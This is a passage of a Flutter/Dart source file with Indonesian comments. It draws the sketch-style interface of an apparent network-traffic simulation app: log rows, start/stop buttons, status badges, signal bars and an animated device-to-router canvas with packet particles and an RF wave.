                        ),
                        itemCount: _logs.length,
                        itemBuilder: (_, i) {
                          final entry = _logs[i];
                          return Padding(
                            padding: const EdgeInsets.only(bottom: 4),
                            child: Column(
                              children: [
                                Padding(
                                  padding: const EdgeInsets.only(bottom: 3),
                                  child: Row(
                                    crossAxisAlignment:
                                        CrossAxisAlignment.baseline,
                                    textBaseline: TextBaseline.alphabetic,
                                    children: [
                                      Text(
                                        entry.time,
                                        style: TextStyle(
                                          fontFamily: 'CourierPrime',
                                          package: 'google_fonts',
                                          fontSize: 11.5,
                                          color: inkFaint,
                                        ),
                                      ),
                                      const SizedBox(width: 10),
                                      SizedBox(
                                        width: 40,
                                        child: Text(
                                          entry.level,
                                          style: TextStyle(
                                            fontFamily: 'CourierPrime',
                                            package: 'google_fonts',
                                            fontSize: 11.5,
                                            fontWeight: FontWeight.bold,
                                            color: _levelColor(entry.level),
                                          ),
                                        ),
                                      ),
                                      const SizedBox(width: 6),
                                      Expanded(
                                        child: Text(
                                          entry.message,
                                          style: TextStyle(
                                            fontFamily: 'CourierPrime',
                                            package: 'google_fonts',
                                            fontSize: 11.5,
                                            fontWeight: FontWeight.w500,
                                            color: ink,
                                            height: 1.55,
                                          ),
                                        ),
                                      ),
                                    ],
                                  ),
                                ),
                                _DashedLine(
                                  color: ink.withOpacity(0.1),
                                  strokeWidth: 1,
                                  dashWidth: 4,
                                  dashSpace: 3,
                                ),
                              ],
                            ),
                          );
                        },
                      ),
                    ),
            ),
          ],
        ),
      ),
    );
  }

  Color _levelColor(String level) {
    switch (level) {
      case "INFO":
        return inkSoft;
      case "SIM":
        return violet;
      case "TX":
        return const Color(0xFFB91C1C);
      case "STAT":
        return const Color(0xFF047857);
      case "WARN":
        return const Color(0xFFB45309);
      default:
        return inkSoft;
    }
  }
}

// =================================================================
// ================= WIDGET BANTU TAMPILAN =========================
// =================================================================

class _SketchButton extends StatelessWidget {
  final Widget child;
  final VoidCallback? onTap;
  final Size size;
  final BorderRadius radius;
  final Color bg;

  const _SketchButton({
    required this.child,
    this.onTap,
    this.size = const Size(40, 40),
    required this.radius,
    this.bg = Colors.white,
  });

  @override
  Widget build(BuildContext context) {
    return GestureDetector(
      onTap: onTap,
      child: Container(
        height: size.height,
        width: size.width,
        decoration: BoxDecoration(
          color: bg,
          borderRadius: radius,
          border: Border.all(color: const Color(0xFF1E1B2E), width: 2),
          boxShadow: const [
            BoxShadow(
              color: Color(0xFF1E1B2E),
              offset: Offset(3, 3),
              blurRadius: 0,
            ),
          ],
        ),
        child: Center(child: child),
      ),
    );
  }
}

class _SketchCtaButton extends StatelessWidget {
  final bool isKilling;
  final VoidCallback onTap;

  const _SketchCtaButton({required this.isKilling, required this.onTap});

  @override
  Widget build(BuildContext context) {
    const ink = Color(0xFF1E1B2E);
    return GestureDetector(
      onTap: onTap,
      child: Container(
        height: 56,
        width: double.infinity,
        decoration: BoxDecoration(
          color: isKilling ? const Color(0xFFDC2626) : const Color(0xFF6D28D9),
          borderRadius: const BorderRadius.only(
            topLeft: Radius.circular(255),
            topRight: Radius.circular(15),
            bottomRight: Radius.circular(225),
            bottomLeft: Radius.circular(15),
          ),
          border: Border.all(color: ink, width: 2.5),
          boxShadow: const [
            BoxShadow(color: ink, offset: Offset(4, 5), blurRadius: 0),
          ],
        ),
        child: Row(
          mainAxisAlignment: MainAxisAlignment.center,
          children: [
            Icon(
              isKilling ? Icons.stop : Icons.bolt,
              size: isKilling ? 18 : 22,
              color: Colors.white,
            ),
            const SizedBox(width: 10),
            Text(
              isKilling ? "STOP SIMULATION" : "START SIMULATION",
              style: const TextStyle(
                fontFamily: 'ArchitectsDaughter',
                package: 'google_fonts',
                fontSize: 16,
                fontWeight: FontWeight.bold,
                color: Colors.white,
                letterSpacing: 2.0,
              ),
            ),
          ],
        ),
      ),
    );
  }
}

class _SketchTextButton extends StatelessWidget {
  final VoidCallback? onPressed;
  final String label;
  final IconData icon;

  const _SketchTextButton({
    this.onPressed,
    required this.label,
    required this.icon,
  });

  @override
  Widget build(BuildContext context) {
    return Opacity(
      opacity: onPressed == null ? 0.4 : 1,
      child: InkWell(
        onTap: onPressed,
        borderRadius: BorderRadius.circular(8),
        hoverColor: const Color(0xFFFEF3C7),
        child: Container(
          padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 4),
          decoration: BoxDecoration(
            borderRadius: BorderRadius.circular(8),
          ),
          child: Row(
            children: [
              Icon(icon, size: 14, color: const Color(0xFF4B465C)),
              const SizedBox(width: 6),
              Text(
                label,
                style: const TextStyle(
                  fontFamily: 'PatrickHand',
                  package: 'google_fonts',
                  fontSize: 14,
                  fontWeight: FontWeight.bold,
                  color: Color(0xFF4B465C),
                ),
              ),
            ],
          ),
        ),
      ),
    );
  }
}

class _CopyButton extends StatefulWidget {
  final String value;
  final TextEditingController dialController;

  const _CopyButton({required this.value, required this.dialController});

  @override
  State<_CopyButton> createState() => _CopyButtonState();
}

class _CopyButtonState extends State<_CopyButton> {
  bool _copied = false;

  Future<void> _copy() async {
    widget.dialController.text = widget.value;
    await Clipboard.setData(ClipboardData(text: widget.value));
    if (!mounted) return;
    setState(() => _copied = true);
    Future.delayed(const Duration(milliseconds: 1500), () {
      if (mounted) setState(() => _copied = false);
    });
  }

  @override
  Widget build(BuildContext context) {
    return InkWell(
      onTap: _copy,
      borderRadius: BorderRadius.circular(8),
      hoverColor: const Color(0xFFEDE9FE),
      child: SizedBox(
        height: 28,
        width: 28,
        child: Center(
          child: Icon(
            _copied ? Icons.check : Icons.copy,
            size: 14,
            color:
                _copied ? const Color(0xFF059669) : const Color(0xFF4B465C),
          ),
        ),
      ),
    );
  }
}

class _StatusBadge extends StatelessWidget {
  final bool isKilling;
  final bool isOffline;
  final Animation<double> pulse;

  const _StatusBadge({
    required this.isKilling,
    required this.isOffline,
    required this.pulse,
  });

  @override
  Widget build(BuildContext context) {
    const ink = Color(0xFF1E1B2E);
    final bg = isKilling
        ? const Color(0xFFFEE2E2)
        : isOffline
            ? const Color(0xFFFEF3C7)
            : const Color(0xFFD1FAE5);
    final fg = isKilling
        ? const Color(0xFF991B1B)
        : isOffline
            ? const Color(0xFF78350F)
            : const Color(0xFF065F46);
    final dot = isKilling
        ? const Color(0xFFEF4444)
        : isOffline
            ? const Color(0xFFFBBF24)
            : const Color(0xFF10B981);

    return Container(
      padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 4),
      decoration: BoxDecoration(
        color: bg,
        borderRadius: const BorderRadius.only(
          topLeft: Radius.circular(255),
          topRight: Radius.circular(25),
          bottomRight: Radius.circular(225),
          bottomLeft: Radius.circular(25),
        ),
        border: Border.all(color: ink, width: 2),
        boxShadow: const [
          BoxShadow(color: ink, offset: Offset(2, 2), blurRadius: 0),
        ],
      ),
      child: Row(
        mainAxisSize: MainAxisSize.min,
        children: [
          AnimatedBuilder(
            animation: pulse,
            builder: (_, __) => Opacity(
              opacity: isKilling ? pulse.value : 1.0,
              child: Container(
                height: 8,
                width: 8,
                decoration: BoxDecoration(
                  color: dot,
                  shape: BoxShape.circle,
                  border: Border.all(color: ink, width: 1),
                ),
              ),
            ),
          ),
          const SizedBox(width: 6),
          Text(
            isKilling ? "AKTIF" : isOffline ? "TERPUTUS" : "SIAGA",
            style: TextStyle(
              fontFamily: 'CourierPrime',
              package: 'google_fonts',
              fontSize: 10.5,
              fontWeight: FontWeight.bold,
              color: fg,
              letterSpacing: 0.6,
            ),
          ),
        ],
      ),
    );
  }
}

class _SignalBars extends StatelessWidget {
  final int activeBars;
  final bool isKilling;
  final Animation<double> pulse;

  const _SignalBars({
    required this.activeBars,
    required this.isKilling,
    required this.pulse,
  });

  @override
  Widget build(BuildContext context) {
    const ink = Color(0xFF1E1B2E);
    final activeColor =
        isKilling ? const Color(0xFFEF4444) : const Color(0xFF10B981);

    return Row(
      crossAxisAlignment: CrossAxisAlignment.end,
      children: List.generate(4, (i) {
        final h = [6.0, 10.0, 14.0, 18.0][i];
        final active = (i + 1) <= activeBars;
        return AnimatedBuilder(
          animation: pulse,
          builder: (_, __) => Container(
            margin: const EdgeInsets.only(left: 3),
            height: h,
            width: 4,
            decoration: BoxDecoration(
              color: active ? activeColor : ink.withOpacity(0.1),
              borderRadius: BorderRadius.circular(1.5),
              border: Border.all(color: ink, width: 1.0),
            ),
          ),
        );
      }),
    );
  }
}

// Efek skeleton shimmer versi kertas untuk NetworkInfoCard saat scanning
class _SkeletonShimmer extends StatelessWidget {
  final Animation<double> animation;
  final double width;
  final double height;

  const _SkeletonShimmer({
    required this.animation,
    required this.width,
    required this.height,
  });

  @override
  Widget build(BuildContext context) {
    return AnimatedBuilder(
      animation: animation,
      builder: (_, __) {
        final slide = animation.value * 2 - 1;
        return Container(
          width: width,
          height: height,
          decoration: BoxDecoration(
            borderRadius: BorderRadius.circular(6),
            gradient: LinearGradient(
              begin: Alignment(slide - 1, 0),
              end: Alignment(slide + 1, 0),
              colors: [
                const Color(0xFF1E1B2E).withOpacity(0.06),
                const Color(0xFF1E1B2E).withOpacity(0.14),
                const Color(0xFF1E1B2E).withOpacity(0.06),
              ],
            ),
          ),
        );
      },
    );
  }
}

// Garis putus-putus horizontal (menggantikan border-dashed di Tailwind)
class _DashedLine extends StatelessWidget {
  final Color color;
  final double strokeWidth;
  final double dashWidth;
  final double dashSpace;

  const _DashedLine({
    required this.color,
    this.strokeWidth = 1.5,
    this.dashWidth = 5,
    this.dashSpace = 4,
  });

  @override
  Widget build(BuildContext context) {
    return SizedBox(
      height: strokeWidth,
      width: double.infinity,
      child: CustomPaint(
        painter: _DashedLinePainter(
          color: color,
          strokeWidth: strokeWidth,
          dashWidth: dashWidth,
          dashSpace: dashSpace,
          isVertical: false,
        ),
      ),
    );
  }
}

// Garis putus-putus vertikal (menggantikan divide-x-2 divide-dashed di Tailwind)
class _DashedVerticalLine extends StatelessWidget {
  final Color color;
  final double strokeWidth;
  final double dashHeight;
  final double dashSpace;

  const _DashedVerticalLine({
    required this.color,
    this.strokeWidth = 1.5,
    this.dashHeight = 5,
    this.dashSpace = 4,
  });

  @override
  Widget build(BuildContext context) {
    return SizedBox(
      width: strokeWidth,
      height: double.infinity,
      child: CustomPaint(
        painter: _DashedLinePainter(
          color: color,
          strokeWidth: strokeWidth,
          dashWidth: dashHeight,
          dashSpace: dashSpace,
          isVertical: true,
        ),
      ),
    );
  }
}

class _DashedLinePainter extends CustomPainter {
  final Color color;
  final double strokeWidth;
  final double dashWidth;
  final double dashSpace;
  final bool isVertical;

  _DashedLinePainter({
    required this.color,
    required this.strokeWidth,
    required this.dashWidth,
    required this.dashSpace,
    required this.isVertical,
  });

  @override
  void paint(Canvas canvas, Size size) {
    final paint = Paint()
      ..color = color
      ..strokeWidth = strokeWidth;

    if (isVertical) {
      double y = 0;
      final x = size.width / 2;
      while (y < size.height) {
        canvas.drawLine(
          Offset(x, y),
          Offset(x, min(y + dashWidth, size.height)),
          paint,
        );
        y += dashWidth + dashSpace;
      }
    } else {
      double x = 0;
      final y = size.height / 2;
      while (x < size.width) {
        canvas.drawLine(
          Offset(x, y),
          Offset(min(x + dashWidth, size.width), y),
          paint,
        );
        x += dashWidth + dashSpace;
      }
    }
  }

  @override
  bool shouldRepaint(covariant _DashedLinePainter oldDelegate) =>
      oldDelegate.color != color || oldDelegate.strokeWidth != strokeWidth;
}

// Kotak dengan border putus-putus membulat (untuk SIMULATION MODE & meta dialog)
class _DashedRRectBox extends StatelessWidget {
  final Widget child;
  final Color borderColor;
  final double strokeWidth;
  final double radius;
  final Color backgroundColor;
  final EdgeInsetsGeometry padding;

  const _DashedRRectBox({
    required this.child,
    required this.borderColor,
    required this.strokeWidth,
    required this.radius,
    required this.backgroundColor,
    required this.padding,
  });

  @override
  Widget build(BuildContext context) {
    return CustomPaint(
      painter: _DashedRRectPainter(
        color: borderColor,
        strokeWidth: strokeWidth,
        radius: radius,
        backgroundColor: backgroundColor,
      ),
      child: Padding(
        padding: padding,
        child: child,
      ),
    );
  }
}

class _DashedRRectPainter extends CustomPainter {
  final Color color;
  final double strokeWidth;
  final double radius;
  final Color backgroundColor;

  _DashedRRectPainter({
    required this.color,
    required this.strokeWidth,
    required this.radius,
    required this.backgroundColor,
  });

  @override
  void paint(Canvas canvas, Size size) {
    final rrect = RRect.fromRectAndRadius(
      Offset.zero & size,
      Radius.circular(radius),
    );
    canvas.drawRRect(rrect, Paint()..color = backgroundColor);

    final borderPaint = Paint()
      ..color = color
      ..style = PaintingStyle.stroke
      ..strokeWidth = strokeWidth;

    final path = Path()..addRRect(rrect);
    for (final metric in path.computeMetrics()) {
      double dist = 0;
      while (dist < metric.length) {
        final next = min(dist + 5, metric.length);
        canvas.drawPath(metric.extractPath(dist, next), borderPaint);
        dist += 9;
      }
    }
  }

  @override
  bool shouldRepaint(covariant _DashedRRectPainter oldDelegate) =>
      oldDelegate.color != color ||
      oldDelegate.backgroundColor != backgroundColor;
}

// Latar kertas notebook: grid kotak biru 24px + garis margin merah 28px
class _NotebookBgPainter extends CustomPainter {
  @override
  void paint(Canvas canvas, Size size) {
    final bg = Paint()..color = const Color(0xFFFDFBF7);
    canvas.drawRect(Offset.zero & size, bg);

    final grid = Paint()
      ..color = const Color(0xFF3B82F6).withOpacity(0.085)
      ..strokeWidth = 1;
    for (double x = 0; x <= size.width; x += 24) {
      canvas.drawLine(Offset(x, 0), Offset(x, size.height), grid);
    }
    for (double y = 0; y <= size.height; y += 24) {
      canvas.drawLine(Offset(0, y), Offset(size.width, y), grid);
    }

    final margin = Paint()
      ..color = const Color(0xFFEF4444).withOpacity(0.14)
      ..strokeWidth = 1;
    canvas.drawLine(const Offset(28, 0), const Offset(28, size.height), margin);
  }

  @override
  bool shouldRepaint(covariant CustomPainter oldDelegate) => false;
}

// Progress bar arsiran spidol (.marker-hatch) dengan scan-bar beranimasi
class _MarkerHatchBar extends CustomPainter {
  final Animation<double> animation;

  _MarkerHatchBar({required this.animation});

  @override
  bool shouldRepaint(covariant _MarkerHatchBar old) => true;

  @override
  void paint(Canvas canvas, Size size) {
    final bg = Paint()..color = const Color(0xFFFDFBF7);
    canvas.drawRect(Offset.zero & size, bg);

    final t = animation.value;
    final barW = size.width * 0.4;
    final xPos = (t * 3.6 - 1.0) * barW;
    final r = Rect.fromLTWH(xPos, 0, barW, size.height);

    canvas.save();
    canvas.clipRect(r);

    // Latar merah muda di dalam scan-bar
    canvas.drawRect(r, Paint()..color = const Color(0xFFF87171));

    // Garis arsiran diagonal merah tua (-45 deg)
    final hatch = Paint()
      ..color = const Color(0xFFDC2626)
      ..strokeWidth = 4.2;
    for (double x = r.left - size.height; x < r.right + size.height; x += 8.5) {
      canvas.drawLine(
        Offset(x, r.bottom),
        Offset(x + size.height, r.top),
        hatch,
      );
    }
    canvas.restore();

    // Border kanan blok arsiran
    final edge = Paint()
      ..color = const Color(0xFF1E1B2E)
      ..strokeWidth = 2;
    canvas.drawLine(r.topRight, r.bottomRight, edge);
  }
}

// Kanvas stage utama — padanan SignalStage.tsx
class _StageCanvas extends StatefulWidget {
  final bool isKilling;
  final bool isOffline;
  final String deviceIp;
  final String routerIp;
  final String frequency;
  final String currentPpsText;
  final int? latency;
  final String intensityLabel;
  final double waveAmp;
  final double particleRate;
  final Animation<double> pulse;
  final Color ink;
  final Color inkSoft;
  final Color red;
  final Color violet;

  const _StageCanvas({
    required this.isKilling,
    required this.isOffline,
    required this.deviceIp,
    required this.routerIp,
    required this.frequency,
    required this.currentPpsText,
    required this.latency,
    required this.intensityLabel,
    required this.waveAmp,
    required this.particleRate,
    required this.pulse,
    required this.ink,
    required this.inkSoft,
    required this.red,
    required this.violet,
  });

  @override
  State<_StageCanvas> createState() => _StageCanvasState();
}

class _StageCanvasState extends State<_StageCanvas> {
  final List<_Particle> _particles = [];
  final List<_Ring> _rings = [];
  final List<double> _waveHistory = List<double>.filled(96, 0);
  double _phase = 0;
  double _smoothEnergy = 0;
  double _lastTs = 0;
  late final Ticker _ticker;

  @override
  void initState() {
    super.initState();
    _ticker = createTicker(_onTick)..start();
    for (int i = 0; i < 96; i++) {
      if (widget.isOffline) continue;
      final p = i * 0.22;
      _waveHistory[i] = (sin(p) * 0.45 + sin(p * 2.3 + 1.1) * 0.3) * 0.14;
    }
  }

  void _onTick(Duration elapsed) {
    final ts = elapsed.inMicroseconds / 1e6;
    final dt = (_lastTs == 0) ? 0.016 : (ts - _lastTs).clamp(0.0, 0.05);
    _lastTs = ts;
    _phase += dt * (widget.isKilling ? (4.2 + widget.waveAmp * 3.5) : 1.5);
    final targetEnergy =
        widget.isOffline ? 0.0 : (widget.isKilling ? widget.waveAmp : 0.16);
    _smoothEnergy += (targetEnergy - _smoothEnergy) * min(1, dt * 4.5);
    if (mounted) setState(() {});
  }

  @override
  void dispose() {
    _ticker.dispose();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return LayoutBuilder(
      builder: (context, constraints) {
        final w = constraints.maxWidth;
        final h = constraints.maxHeight;
        if (w <= 0 || h <= 0) return const SizedBox.shrink();
        return CustomPaint(
          size: Size(w, h),
          painter: _StagePainter(
            isKilling: widget.isKilling,
            isOffline: widget.isOffline,
            phase: _phase,
            smoothEnergy: _smoothEnergy,
            waveAmp: widget.waveAmp,
            particleRate: widget.particleRate,
            particles: _particles,
            rings: _rings,
            waveHistory: _waveHistory,
          ),
          child: _buildOverlay(w, h),
        );
      },
    );
  }

  Widget _buildOverlay(double w, double h) {
    final ink = widget.ink;
    final nodeY = h * 0.38;
    final leftX = w * 0.18;
    final rightX = w * 0.82;
    final isSm = MediaQuery.of(context).size.width >= 640;
    final nodeSize = isSm ? 56.0 : 48.0;
    final iconSize = isSm ? 24.0 : 20.0;

    return Stack(
      clipBehavior: Clip.none,
      children: [
        // Node Perangkat (18% X, 38% Y)
        Positioned(
          left: leftX - (nodeSize / 2),
          top: nodeY - (nodeSize / 2),
          child: Column(
            children: [
              Container(
                height: nodeSize,
                width: nodeSize,
                decoration: BoxDecoration(
                  color: widget.isKilling
                      ? const Color(0xFFFEE2E2)
                      : Colors.white,
                  borderRadius: const BorderRadius.only(
                    topLeft: Radius.circular(48),
                    topRight: Radius.circular(52),
                    bottomRight: Radius.circular(46),
                    bottomLeft: Radius.circular(54),
                  ),
                  border: Border.all(color: ink, width: 2),
                  boxShadow: [
                    BoxShadow(
                      color: ink,
                      offset: const Offset(2.5, 3),
                      blurRadius: 0,
                    ),
                  ],
                ),
                child: Icon(
                  Icons.smartphone,
                  size: iconSize,
                  color: widget.isKilling ? const Color(0xFFB91C1C) : ink,
                ),
              ),
              const SizedBox(height: 10),
              Text(
                "Perangkat",
                style: TextStyle(
                  fontFamily: 'PatrickHand',
                  package: 'google_fonts',
                  fontSize: 13,
                  fontWeight: FontWeight.bold,
                  color: ink,
                ),
              ),
              Container(
                decoration: BoxDecoration(
                  color: Colors.white.withOpacity(0.85),
                  borderRadius: BorderRadius.circular(4),
                ),
                padding: const EdgeInsets.symmetric(horizontal: 4),
                child: Text(
                  widget.deviceIp,
                  style: TextStyle(
                    fontFamily: 'CourierPrime',
                    package: 'google_fonts',
                    fontSize: 10.5,
                    fontWeight: FontWeight.bold,
                    color: widget.inkSoft,
                  ),
                ),
              ),
            ],
          ),
        ),

        // Node Router (82% X, 38% Y)
        Positioned(
          left: rightX - (nodeSize / 2),
          top: nodeY - (nodeSize / 2),
          child: Column(
            children: [
              Container(
                height: nodeSize,
                width: nodeSize,
                decoration: BoxDecoration(
                  color: widget.isOffline
                      ? const Color(0xFFFEF3C7)
                      : widget.isKilling
                          ? widget.red
                          : widget.violet,
                  borderRadius: const BorderRadius.only(
                    topLeft: Radius.circular(52),
                    topRight: Radius.circular(48),
                    bottomRight: Radius.circular(54),
                    bottomLeft: Radius.circular(46),
                  ),
                  border: Border.all(color: ink, width: 2),
                  boxShadow: [
                    BoxShadow(
                      color: ink,
                      offset: const Offset(2.5, 3),
                      blurRadius: 0,
                    ),
                  ],
                ),
                child: Icon(
                  widget.isOffline ? Icons.wifi_off : Icons.router,
                  size: iconSize,
                  color: widget.isOffline
                      ? const Color(0xFF92400E)
                      : Colors.white,
                ),
              ),
              const SizedBox(height: 10),
              Text(
                "Router",
                style: TextStyle(
                  fontFamily: 'PatrickHand',
                  package: 'google_fonts',
                  fontSize: 13,
                  fontWeight: FontWeight.bold,
                  color: ink,
                ),
              ),
              Container(
                decoration: BoxDecoration(
                  color: Colors.white.withOpacity(0.85),
                  borderRadius: BorderRadius.circular(4),
                ),
                padding: const EdgeInsets.symmetric(horizontal: 4),
                child: Text(
                  widget.isOffline ? "Tidak tersedia" : widget.routerIp,
                  style: TextStyle(
                    fontFamily: 'CourierPrime',
                    package: 'google_fonts',
                    fontSize: 10.5,
                    fontWeight: FontWeight.bold,
                    color: widget.isOffline
                        ? const Color(0xFFB45309)
                        : widget.inkSoft,
                  ),
                ),
              ),
            ],
          ),
        ),

        // Pill tengah: NO GATEWAY / pkt/s / PING · ms
        Positioned(
          left: w / 2 - 72,
          top: nodeY - 16,
          child: Container(
            width: 144,
            padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 5),
            decoration: BoxDecoration(
              color: widget.isOffline
                  ? const Color(0xFFFEF3C7)
                  : widget.isKilling
                      ? const Color(0xFFFEE2E2)
                      : Colors.white,
              borderRadius: const BorderRadius.only(
                topLeft: Radius.circular(255),
                topRight: Radius.circular(25),
                bottomRight: Radius.circular(225),
                bottomLeft: Radius.circular(25),
              ),
              border: Border.all(color: ink, width: 2),
              boxShadow: [
                BoxShadow(
                  color: ink,
                  offset: const Offset(2, 2),
                  blurRadius: 0,
                ),
              ],
            ),
            child: Row(
              mainAxisAlignment: MainAxisAlignment.center,
              children: [
                AnimatedBuilder(
                  animation: widget.pulse,
                  builder: (_, __) => Opacity(
                    opacity: (widget.isKilling && !widget.isOffline)
                        ? widget.pulse.value
                        : 1.0,
                    child: Container(
                      height: 8,
                      width: 8,
                      decoration: BoxDecoration(
                        color: widget.isOffline
                            ? const Color(0xFFFBBF24)
                            : widget.isKilling
                                ? widget.red
                                : widget.violet,
                        shape: BoxShape.circle,
                        border: Border.all(color: ink, width: 1),
                      ),
                    ),
                  ),
                ),
                const SizedBox(width: 7),
                Flexible(
                  child: Text(
                    widget.isOffline
                        ? "NO GATEWAY"
                        : widget.isKilling
                            ? "${widget.currentPpsText} pkt/s"
                            : "PING · ${widget.latency ?? '—'} ms",
                    overflow: TextOverflow.ellipsis,
                    style: TextStyle(
                      fontFamily: 'CourierPrime',
                      package: 'google_fonts',
                      fontSize: 11,
                      fontWeight: FontWeight.bold,
                      color: widget.isOffline
                          ? const Color(0xFF78350F)
                          : widget.isKilling
                              ? const Color(0xFF991B1B)
                              : widget.violet,
                    ),
                  ),
                ),
              ],
            ),
          ),
        ),

        // Label pojok kiri-bawah & kanan-bawah
        Positioned(
          left: 14,
          bottom: 8,
          child: Text(
            widget.isKilling
                ? "VIRTUAL TRAFFIC · ${widget.intensityLabel.toUpperCase()}"
                : "RF BASELINE · SKETCH",
            style: TextStyle(
              fontFamily: 'CourierPrime',
              package: 'google_fonts',
              fontSize: 10,
              fontWeight: FontWeight.bold,
              color: widget.inkSoft,
              letterSpacing: 1.2,
            ),
          ),
        ),
        Positioned(
          right: 14,
          bottom: 8,
          child: Text(
            widget.frequency != "-" ? "${widget.frequency} MHz" : "— MHz",
            style: TextStyle(
              fontFamily: 'CourierPrime',
              package: 'google_fonts',
              fontSize: 10,
              fontWeight: FontWeight.bold,
              color: widget.inkSoft,
            ),
          ),
        ),
      ],
    );
  }
}

class _Particle {
  double t = 0;
  double speed = 1;
  double offsetY = 0;
  double size = 3;
}

class _Ring {
  double radius = 26;
  double maxRadius = 92;
  double alpha = 0.65;
}

class _StagePainter extends CustomPainter {
  final bool isKilling;
  final bool isOffline;
  final double phase;
  final double smoothEnergy;
  final double waveAmp;
  final double particleRate;
  final List<_Particle> particles;
  final List<_Ring> rings;
  final List<double> waveHistory;
  int _frameCounter = 0;

  _StagePainter({
    required this.isKilling,
    required this.isOffline,
    required this.phase,
    required this.smoothEnergy,
    required this.waveAmp,
    required this.particleRate,
    required this.particles,
    required this.rings,
    required this.waveHistory,
  });

  @override
  bool shouldRepaint(covariant _StagePainter old) => true;

  @override
  void paint(Canvas canvas, Size size) {
    final w = size.width;
    final h = size.height;
    const dt = 0.016;

    final inkMain = isOffline
        ? const Color.fromARGB(255, 100, 116, 139)
        : isKilling
            ? const Color.fromARGB(255, 220, 38, 38)
            : const Color.fromARGB(255, 109, 40, 217);
    final inkSec = isOffline
        ? const Color.fromARGB(255, 148, 163, 184)
        : isKilling
            ? const Color.fromARGB(255, 244, 63, 94)
            : const Color.fromARGB(255, 139, 92, 246);

    // 1. Grid biru halus 24px
    final grid = Paint()
      ..color = const Color(0xFF3B82F6).withOpacity(0.11)
      ..strokeWidth = 1;
    for (double x = 24; x < w; x += 24) {
      canvas.drawLine(Offset(x, 0), Offset(x, h), grid);
    }
    for (double y = 24; y < h; y += 24) {
      canvas.drawLine(Offset(0, y), Offset(w, y), grid);
    }

    final leftX = w * 0.18;
    final rightX = w * 0.82;
    final nodeY = h * 0.38;

    // 2. Lingkaran arsiran spidol di belakang node
    if (!isOffline) {
      final halo = Paint()
        ..color = inkMain.withOpacity(isKilling ? 0.11 : 0.08);
      canvas.drawCircle(Offset(rightX, nodeY), isKilling ? 46 : 38, halo);
      final halo2 = Paint()
        ..color = inkSec.withOpacity(isKilling ? 0.09 : 0.06);
      canvas.drawCircle(Offset(leftX, nodeY), 34, halo2);
    }

    // 3. Gelombang radar putus-putus
    if (!isOffline) {
      final ringBudget =
          isKilling ? max(18, ((0.78 - waveAmp * 0.4) * 60).round()) : 105;
      _frameCounter++;
      if (_frameCounter >= ringBudget || rings.isEmpty) {
        _frameCounter = 0;
        rings.add(_Ring()
          ..radius = 26
          ..maxRadius = isKilling ? 92 : 74
          ..alpha = isKilling ? 0.65 : 0.4);
        if (rings.length > 6) rings.removeAt(0);
      }
      final ringPaint = Paint()
        ..style = PaintingStyle.stroke
        ..strokeWidth = 1.6;
      for (final r in rings) {
        r.radius += dt * (isKilling ? 62 : 28);
        final progress = (r.radius - 26) / (r.maxRadius - 26);
        if (progress >= 1) continue;
        ringPaint.color = inkMain.withOpacity(r.alpha * (1 - progress));
        _drawDashedCircle(canvas, Offset(rightX, nodeY), r.radius, ringPaint);
      }
    }

    // 4. Garis penghubung & partikel paket data
    final lineStart = leftX + 28;
    final lineEnd = rightX - 28;
    if (lineEnd > lineStart) {
      final line = Paint()
        ..style = PaintingStyle.stroke
        ..strokeWidth = isKilling ? 2 : 1.5;
      if (isOffline) {
        line.color =
            const Color.fromARGB(255, 100, 116, 139).withOpacity(0.45);
      } else {
        line.color = isKilling
            ? inkMain.withOpacity(0.75)
            : const Color(0xFF1E1B2E).withOpacity(0.35);
      }
      _drawDashedLine(
        canvas,
        Offset(lineStart, nodeY),
        Offset(lineEnd, nodeY),
        line,
        isKilling ? 7.0 : 4.0,
        isKilling ? 4.0 : 5.0,
      );

      if (!isOffline) {
        final rate = isKilling ? particleRate : 0.95;
        final targetCount = isKilling ? particleRate.round() : 2;
        while (particles.length < targetCount) {
          particles.add(_Particle()
            ..t = particles.length / max(1, targetCount)
            ..speed = isKilling ? (0.85 + Random().nextDouble() * 0.75) : 0.45
            ..offsetY = isKilling ? (Random().nextDouble() - 0.5) * 20 : 0
            ..size = isKilling ? (2.6 + Random().nextDouble() * 1.4) : 2.8);
        }
        while (particles.length > targetCount) {
          particles.removeLast();
        }
        for (final p in particles) {
          p.t += dt * p.speed * (rate / 14.0) * 1.1;
          if (p.t >= 1) p.t = 0;
        }
        final span = lineEnd - lineStart;
        for (final p in particles) {
          final x = lineStart + span * p.t;
          final arc = sin(p.t * pi) * p.offsetY;
          final y = nodeY + arc;
          final edgeFade = sin(p.t * pi);
          final a = (isKilling ? 0.85 : 0.9) * min(1, edgeFade * 2);
          if (a <= 0.01) continue;

          if (isKilling) {
            final tailLen = 10 + p.speed * 7;
            final tail = Paint()
              ..color = inkMain.withOpacity(a * 0.45)
              ..strokeWidth = 2
              ..strokeCap = StrokeCap.round;
            canvas.drawLine(
              Offset(max(lineStart, x - tailLen), y),
              Offset(x, y),
              tail,
            );
          }

          final dot = Paint()..color = inkMain.withOpacity(a);
          canvas.drawCircle(Offset(x, y), p.size, dot);
          final dotBorder = Paint()
            ..style = PaintingStyle.stroke
            ..color = const Color(0xFF1E1B2E).withOpacity(a * 0.85)
            ..strokeWidth = 1.1;
          canvas.drawCircle(Offset(x, y), p.size, dotBorder);
        }
      }
    }

    // 5. Garis dasar gelombang RF
    final waveBaseY = h - 34;
    final baseLine = Paint()
      ..color = const Color(0xFF1E1B2E).withOpacity(0.2)
      ..strokeWidth = 1;
    _drawDashedLine(
      canvas,
      Offset(0, waveBaseY),
      Offset(w, waveBaseY),
      baseLine,
      3,
      4,
    );

    // 6. Kurva gelombang RF
    const waveMaxH = 26.0;
    final path = Path();
    final stepX = w / (waveHistory.length - 1);

    if (!isOffline) {
      final base = sin(phase) * 0.45 +
          sin(phase * 2.3 + 1.1) * 0.3 +
          cos(phase * 0.7) * 0.25;
      final jitter = isKilling
          ? (Random().nextDouble() - 0.5) * 0.9
          : (Random().nextDouble() - 0.5) * 0.2;
      final nextVal = (base * 0.65 + jitter * 0.55) * smoothEnergy;
      waveHistory.removeAt(0);
      waveHistory.add(nextVal);
    } else {
      waveHistory.removeAt(0);
      waveHistory.add(0.0);
    }

    for (int i = 0; i < waveHistory.length; i++) {
      final x = i * stepX;
      final y = waveBaseY - waveHistory[i] * waveMaxH;
      if (i == 0) {
        path.moveTo(x, y);
      } else {
        final prevX = (i - 1) * stepX;
